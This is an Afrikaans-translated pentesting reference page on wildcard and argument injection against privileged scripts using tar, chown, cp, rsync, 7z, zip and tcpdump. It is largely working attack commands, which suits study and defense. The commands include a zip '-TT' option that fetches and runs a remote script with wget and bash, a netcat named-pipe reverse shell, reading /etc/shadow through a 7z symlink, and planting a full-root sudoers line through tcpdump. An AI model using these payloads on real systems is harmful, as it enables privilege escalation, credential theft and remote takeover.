# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Wildekaarte Spaartruuks

{{#include ../../banners/hacktricks-training.md}}

> Wildcard- (ook genoem *glob*-) **argumentinspuiting** vind plaas wanneer ’n bevoorregte skrip ’n Unix-binêre lêer soos `tar`, `chown`, `rsync`, `zip`, `7z`, … met ’n ongekwoteerde jokerteken soos `*` uitvoer.  
> Omdat die dop die jokerteken uitbrei **voordat** die binêre lêer uitgevoer word, kan ’n aanvaller wat lêers in die werkdirectory kan skep, lêername saamstel wat met `-` begin, sodat hulle as **opsies in plaas van data** geïnterpreteer word, en sodoende arbitrêre vlae of selfs opdragte insmokkel.<sup>[[6]](#references)</sup>
> Hierdie bladsy versamel nuttige primitiewe en onlangse navorsing tot en met 2026.

Vir die opsporing van bevoorregte take, sien [cron en systemd-tydskakelaars](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Vir rsync-blootstelling wat spesifiek op daemone van toepassing is, sien [penetrasietoetsing van rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## chown / chmod

Jy kan **die eienaar/groep of toestemmingsbisse van ’n verwysingslêer kopieer** deur die `--reference`-vlag te misbruik wanneer ’n opsieagtige lêernaam deur ’n wildekaart uitgebrei word.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Wanneer root later iets soos die volgende uitvoer:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

Die uitgebreide `--reference=.drf.php` oorheers die uitdruklike eienaar/modus, wat veroorsaak dat ooreenstemmende lêers metadata van `.drf.php` erf (en, met die opstelling hier bo, deur die aanvaller geskryf kan word).<sup>[[6]](#references)</sup>

Gaan die hele bevoorregte hulpprogram na, nie net sy `chown`-reël nie. ’n Eienaarskapverandering kan set-user-ID- of set-group-ID-bisse uitvee; [POSIX laat die bevoorregte geval aan die implementering oor](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). ’n Latere `chmod` in dieselfde taak kan daardie bisse herstel op lêers wat dit vroeër gekies het, en sodoende die uitkoms verander. Bevestig die werklike opdragvolgorde, die skryfbare gids wat die glob bevat, die betrokke lêer en skakelh gedrag, die uiteindelike eienaar en modus, en of die lêerstelselmontering set-user-ID eerbiedig voordat jy dit as ’n uitvoerbare voorregspad beskou. As die hulpprogram onleesbaar is, bly dié stappe onbekend.

*PoC en hulpmiddel*: [`wildpwn`](https://github.com/localh0t/wildpwn) (gekombineerde aanval).<sup>[[7]](#references)</sup>
Sien ook die klassieke DefenseCode-artikel vir besonderhede.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` in ’n bevoorregte skrip

Gaan ’n skrip na wat as root loop en vanaf die werkgids wat die oproeper gekies het, met ’n ongekwalifiseerde glob kopieer, soos `cp .version * /etc/app/staged/`, wanneer ’n gebruiker met laer voorregte daar lêername kan skep. GNU `cp` kan ’n lêernaam wat met ’n koppelteken begin en deur `*` uitgebrei is, as ’n opsie ontleed. Die `--preserve=mode`-opsie kan bronmodus-bisse op ’n nuwe kopie behou, en `--target-directory` kan die kopieerbestemming verander. Albei gevolge vereis dat die presiese skriptak, bestemmingsituasie, effektiewe voorregte, lêerstelselbeleid en GNU `cp`-gedrag geverifieer word; die teks van ’n sudo-reël of skrip alleen bewys nie voorregverhoging nie. Deur operande met `./` voor te sit of opsie-ontleding met `--` te beëindig, word hierdie interpretasie as ’n opsie van ’n naam wat met ’n koppelteken begin, vir GNU `cp` verhoed ([GNU Coreutils-vrae en -antwoorde](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [`cp`-handleiding](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Voer arbitrêre opdragte uit deur GNU tar se **kontrolepunt** -funksie en kontrolepuntaksies te misbruik.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Sodra root byvoorbeeld `tar -czf /root/backup.tgz *` uitvoer, word `shell.sh` as root uitgevoer.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>bsdtar / macOS se saamperser-oorheersingsvoorbehoud

Die verstek-`tar` op onlangse macOS (gebaseer op `libarchive`) bied *nie* GNU tar se `--checkpoint`-koppelvlak nie, maar bsdtar dokumenteer **--use-compress-program** vir die keuse van ’n eksterne saamperser.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Wanneer ’n bevoorregte skrip `tar -cf backup.tar *` uitvoer, kies dit `sh` via die slagoffer se `PATH`, en bsdtar begin dit as die saampresser.<sup>[[11]](#references)</sup> Dit bewys opsie-inspuiting, maar is op sigself nie ’n betroubare primitief vir arbitrêre kode-uitvoering nie: ’n lêernaam wat deur ’n jokerteken geskep word, kan nie `/` bevat nie, en bsdtar verskaf argiefdata eerder as ’n aanvallergekose shell-opdrag. Kode-uitvoering vereis ook ’n beheerbare uitvoerbare lêer wat via `PATH` opgelos word, of ’n ander argumentkanaal waarmee ’n bruikbare program benoem kan word.

---

## rsync

Met `rsync` kan jy die afgeleë shell of die afgeleë binêre lêer met opdragreëlvlae soos `-e` en `--rsync-path` oorheers.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

As root later die gids argiveer met `rsync -az * backup:/srv/`, kan die ingespuite vlag ’n shell via die afgeleë-shellmeganisme uitvoer.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (`rsync`-modus).

---

## 7-Zip / 7z / 7za

Selfs wanneer die bevoorregte skrip *ter voorkoming* die jokerteken met `--` voorafgaan (om te keer dat opsies ontleed word), aanvaar die 7-Zip-opdragreëlkoppelvlak **lêerlys-lêers** wanneer die lêernaam met `@` voorafgegaan word. Deur dit met ’n simboliese skakel te kombineer, kan jy *enige lêers eksfiltreer*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

As root iets soos die volgende uitvoer:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

Sal 7-Zip probeer om `root.txt` (→ `/etc/shadow`) as ’n lêerlys te lees en dan ophou, terwyl dit **die inhoud na stderr druk**.<sup>[[13]](#references)</sup>

Dit werk steeds met `-- *`, omdat die 7-Zip-opdragreëlkoppelvlak uitdruklik beide gewone lêername en `@listfiles` as posisionele invoere aanvaar; ’n letterlike lêernaam soos `@root.txt` word dus steeds spesiaal hanteer.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Argiefnaam-inspuiting in Info-ZIP `zip -T`

’n Afsonderlike sink bestaan wanneer ’n bevoorregte omhulsel **’n argief met ’n aanvallergekose naam toets** met `zip -T`, selfs al gee die omhulsel daardie naam as een aangehaalde argument deur en brei dit nooit `*` uit nie. Geaffekteerde Unix Info-ZIP-bouweergawes voeg die argiefpadnaam in by die opdrag wat gebruik word om die toetser aan te roep. Dopmeta-karakters in die argief se **lêernaam**, nie ’n argiefinskrywing of ’n ingevoegde `-TT`-opsie nie, kan dan kode uitvoer met die omhulsel se identiteit.<sup>[[19]](#references)[[20]](#references)</sup>

Kontroleer die geïnstalleerde pakket se pleisterstatus: Debian het dit in `zip` 3.0-16 reggestel, en verskafferterugporte kan ’n ander weergawe gebruik. Die macOS-`zip`-bouweergawe is nie deur die oorspronklike verslag geraak nie.<sup>[[19]](#references)[[21]](#references)</sup>

In ’n weggooitoetsgids op ’n geaffekteerde bouweergawe skep hierdie onskadelike toets ’n argief waarvan die letterlike lêernaam dop-sintaksis bevat, en vra dan vir `zip -T` om dit te toets. Die merkerlêer wys dat die toetseropdrag deur ’n dop geïnterpreteer is; dit vereis **nie** beheer oor die argief se inhoud nie, buiten die skep van ’n geldige argief.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Lêername van lede wat soos opsies lyk

Twee ander praktiese primitiewe bestaan wanneer ’n toepassing lêername wat deur die gebruiker beheer word aan `zip` deurgee (hetsy via ’n jokerteken of deur name op te som sonder `--`). Hiervoor moet die argumente wat as *lede* deurgegee word, beheer word, eerder as die argiefpadnaam.<sup>[[2]](#references)[[3]](#references)</sup>

- RCE via toetskoppelhaak: `-T` aktiveer “argief toets” en `-TT <cmd>` vervang die toetser met ’n arbitrêre program (lang vorm: `--unzip-command <cmd>`). As jy lêername kan inspuit wat met `-` begin, verdeel die vlae oor afsonderlike lêername sodat die ontleding van kort opsies werk.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Notas
- Moenie ’n enkele lêernaam soos `'-T -TT <cmd>'` probeer nie — kort opsies word karakter vir karakter ontleed en dit sal misluk. Gebruik afsonderlike tekens soos getoon.<sup>[[3]](#references)</sup>
- As die toepassing skuinsstrepe uit lêername verwyder, haal dit van ’n kaal gasheer/IP-adres af (verstekpad `/index.html`), stoor dit dan plaaslik met `-O` en voer dit uit.<sup>[[3]](#references)</sup>
- Jy kan ontleding ontfout met `-sc` (wys verwerkte argv) of `-h2` (meer hulp) om te verstaan hoe jou tekens verwerk word.<sup>[[3]](#references)</sup>

Voorbeeld (plaaslike gedrag met zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Data-eksfiltrasie/lekkasie: As die weblaag `zip` se stdout/stderr weergee (algemeen met eenvoudige omhulsels), sal ingespuite vlae soos `--help` of foute weens ongeldige opsies in die HTTP-antwoord verskyn. Dit bevestig opdragreël-inspuiting en help om die loonvrag te verfyn.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Bykomende kandidate vir opsie-inspuiting

Wanneer ’n bevoorregte omhulsel ’n skryfbare gids met ’n jokerteken uitbrei, is dit die moeite werd om hierdie gedokumenteerde opsie-inspuitingspunte na te gaan.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Binêr | Vlag om te misbruik | Effek |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Gee ’n opdragstring aan ’n dop |
| `git`   | `-c core.sshCommand=<cmd>` | Gebruik `<cmd>` in plaas van SSH vir Git-ophaal/-stuur |
| `scp`   | `-S <program>` | Gebruik ’n alternatiewe SSH-versoenbare verbindingsprogram |

Hierdie primitiewe is nuttige kontroles buiten die klassieke *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Soek na kwesbare omhulsels en take

Onlangse gevallestudies en riglyne vir opsporing toon dat jokerteken-/argv-inspuiting nie meer net ’n **cron + tar** -probleem is nie.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Dieselfde soort fout kom steeds voor in:

- webkenmerke wat “alles as zip/tar aflaai” vanaf aanvallersbeheerde oplaai-gidse
- ontfoutingsdoppe van verskaffers/toestelle wat ’n **tcpdump** -omhulsel blootstel met lêernaam-/filtervelde wat deur ’n aanvaller beheer word
- rugsteun- of rotasietake wat `tar`, `rsync`, `7z`, `zip`, `chown` of `chmod` op skryfbare gidse uitvoer

Nuttige triage-opdragte (die `pspy`-aanroep gebruik die gedokumenteerde vlae vir proses-/lêergebeurtenisse en intervalle).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Vinnige heuristieke:

- `-- *` is ’n goeie oplossing vir baie GNU-nutsprogramme, maar **nie** vir `7z`/`7za` nie, omdat `@listfiles` afsonderlik ontleed word.<sup>[[13]](#references)</sup>
- Soek vir `zip`-omhulsels wat lêername wat deur gebruikers beheer word, direk opsom; kortopsie-ontleding (`-T` + `-TT <cmd>`) werk steeds, selfs sonder ’n dop-jokerteken.<sup>[[2]](#references)[[3]](#references)</sup>
- Gee vir `tcpdump` spesiale aandag aan omhulsels waarmee jy **uitvoerlêername**, **rotasie-instellings** of **argumente vir die terugspeel van vasleggingslêers** kan beheer.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>tcpdump-rotasiehake (-G/-W/-z): RCE via argv-inspuiting in omhulsels

Wanneer ’n beperkte dop of verskaffer-omhulsel ’n `tcpdump`-opdragreël saamstel deur velde wat deur gebruikers beheer word (bv. ’n “lêernaam”-parameter) aaneen te voeg sonder streng aanhaling of validering, kan jy ekstra `tcpdump`-vlae insmokkel. Die kombinasie van `-G` (tydgebaseerde rotasie), `-W` (beperk die aantal lêers) en `-z <cmd>` (opdrag ná rotasie) maak arbitrêre opdraguitvoering moontlik as die gebruiker wat tcpdump uitvoer (dikwels root op toestelle).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Jy kan die `argv` wat aan `tcpdump` deurgegee word, beïnvloed (bv. deur ’n omhulsel soos `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Die omhulsel ontsmet nie spasies of tekens wat met `-` begin in die lêernaamveld nie.<sup>[[4]](#references)</sup>

Klassieke PoC (voer ’n omgekeerde-dop-skrip vanaf ’n skryfbare pad uit).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` roteer elke sekonde, en `-W 1` stop ná een geroteerde lêer; die vaslegging moet ’n ooreenstemmende pakkie ontvang voordat dit roteer.<sup>[[18]](#references)</sup>
- `-z <cmd>` voer die opdrag ná rotasie een keer per rotasie uit en gee die geslote stoorlêerpad as ’n argument deur; maak seker dat die skrip-/tolkargumenthantering by jou loonvrag pas.<sup>[[18]](#references)</sup>

Variante sonder verwyderbare media:

- As jy enige ander primitief het om lêers te skryf (bv. ’n afsonderlike opdragomslag wat uitvoerherleiding toelaat), plaas jou skrip in ’n bekende pad en aktiveer `-z /path/script.sh`; laat die skrip, indien nodig, self `/bin/sh` aanroep.<sup>[[18]](#references)</sup>
- As ’n verskafferomslag jou toelaat om die geroteerde pad te kies, oudit daardie padbeheer slegs saam met ’n opdrag ná rotasie wat sy stoorlêerargument interpreteer; padbeheer alleen voer nie lêerinhoud uit nie.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump met jokertekens/bykomende argumente → arbitrêre skryf-/leestoegang en worteltoegang

Voorbeeld van ’n anti-patroon in sudoers:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Die reël laat verskeie opsies toe volgens tcpdump se gedokumenteerde ontleder:<sup>[[3]](#references)[[18]](#references)</sup>
- Die `*`-glob en permissiewe patrone beperk slegs die eerste `-w`-argument. `tcpdump` aanvaar verskeie `-w`-opsies; die laaste een geld.<sup>[[3]](#references)[[18]](#references)</sup>
- Die reël beperk nie ander opsies nie, dus word `-Z`, `-r`, `-V`, ens. toegelaat.<sup>[[3]](#references)[[18]](#references)</sup>

Die relevante primitiewe word hieronder gedokumenteer.<sup>[[3]](#references)[[18]](#references)</sup>
- Oorskryf die bestemmingpad met ’n tweede `-w` (die eerste voldoen slegs aan sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Paddeurkruising binne die eerste `-w` om uit die beperkte boom te ontsnap.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Dwing eienaarskap van uitvoer af met `-Z root` (skep lêers wat deur root besit word, enige plek).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- PCAP-gestruktureerde skryf deur ’n vervaardigde opname via `-r` weer te speel. Die `-w`-uitvoer bevat binêre PCAP-opskrifte, dus is dit **nie** ’n algemene presiese grepe-arbitrêre skryfaksie nie. ’n Teksverbruiker soos sudoers kan steeds ’n latere loonvragreël aanvaar ondanks dat die opskrif as ongeldige sintaksis verwerp word; verifieer daardie verbruikergedrag voordat jy op die skryfaksie staatmaak.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Speel ’n PCAP met ’n ingebedde sudoers-reël weer af</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Lees arbitrêre lêers/lek geheime met `-V <file>` (interpreteer ’n lys stoorlêers). Foutdiagnostiek eggo dikwels reëls en lek sodoende inhoud.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: Zip-argumentinspuiting na RCE + tcpdump sudo-verkeerde opstelling vir voorregverhoging](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - Volledige uitbuitingsketting](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - Potensiële dop via jokertekeninspuiting bespeur](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Terug na die toekoms: Unix-jokertekens op hol (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [GNU Coreutils `chown`-aanroep](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [GNU Coreutils `chmod`-aanroep](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [GNU tar-kontrolepunte](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [bsdtar(1)-handleiding](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [rsync(1)-handleiding](https://download.samba.org/pub/rsync/rsync.1)
- [13] [7-Zip-opdragreëlsintaks](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [flock(1)-handleiding](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [OpenBSD `scp`-handleiding](https://man.openbsd.org/scp)
- [18] [tcpdump(8)-handleiding](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Info-ZIP-toetsopsie-opdrag-inspuiting](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - bekendmaking van Info-ZIP-toetsopsie-opdrag-inspuiting](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - regstelling vir opdrag-inspuiting in Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
